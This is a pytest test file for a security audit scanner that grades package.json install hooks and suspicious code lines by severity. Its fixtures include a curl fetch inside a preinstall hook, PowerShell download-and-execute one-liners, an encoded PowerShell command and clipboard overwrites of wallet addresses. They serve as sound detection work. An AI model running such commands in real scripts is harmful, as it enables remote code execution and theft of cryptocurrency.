import json
from pathlib import Path

import pytest
from audit_support import write_target

from skillctl.audit import scan_directory
from skillctl.audit.models import AuditReport


def scan(tmp_path: Path, files: dict[str, str | bytes]) -> AuditReport:
    return scan_directory(write_target(tmp_path, files))


def severities(report: AuditReport, rule: str) -> set[str]:
    return {f.severity for f in report.findings if f.rule == rule}


@pytest.mark.parametrize(
    ("script", "expected"),
    [
        ({"postinstall": "node setup.js"}, {"medium"}),
        ({"preinstall": "curl https://x.example.invalid/a -o a"}, {"high"}),
        ({"prepare": 'node -e "x()"'}, {"high"}),
        ({"test": "node t.js"}, set()),
    ],
)
def test_au011(tmp_path: Path, script: dict[str, str], expected: set[str]) -> None:
    report = scan(tmp_path, {"package.json": json.dumps({"scripts": script})})
    assert severities(report, "AU011") == expected


@pytest.mark.parametrize(
    "text",
    ['{"scripts": [', "[]", '{"scripts": []}', '{"a": ' + "[" * 100_000],
)
def test_au011_broken_package_json_does_not_crash(tmp_path: Path, text: str) -> None:
    assert severities(scan(tmp_path, {"package.json": text}), "AU011") == set()


@pytest.mark.parametrize(
    ("name", "line", "expected"),
    [
        ("a.py", "run('powershell -EncodedCommand QQ==')", "high"),
        ("a.ps1", "iex (New-Object Net.WebClient).DownloadString($u)", "high"),
        ("a.ps1", "irm $u | iex", "high"),
        ("a.ps1", "Set-Clipboard -Value $addr", "medium"),
        ("a.py", "pyperclip.copy(wallet)", "medium"),
        ("a.js", "clipboardy.writeSync(addr)", "medium"),
    ],
)
def test_au012(tmp_path: Path, name: str, line: str, expected: str) -> None:
    assert expected in severities(scan(tmp_path, {name: line + "\n"}), "AU012")


def test_au012_ignores_markdown(tmp_path: Path) -> None:
    report = scan(tmp_path, {"README.md": "Use Set-Clipboard to copy.\n"})
    assert severities(report, "AU012") == set()
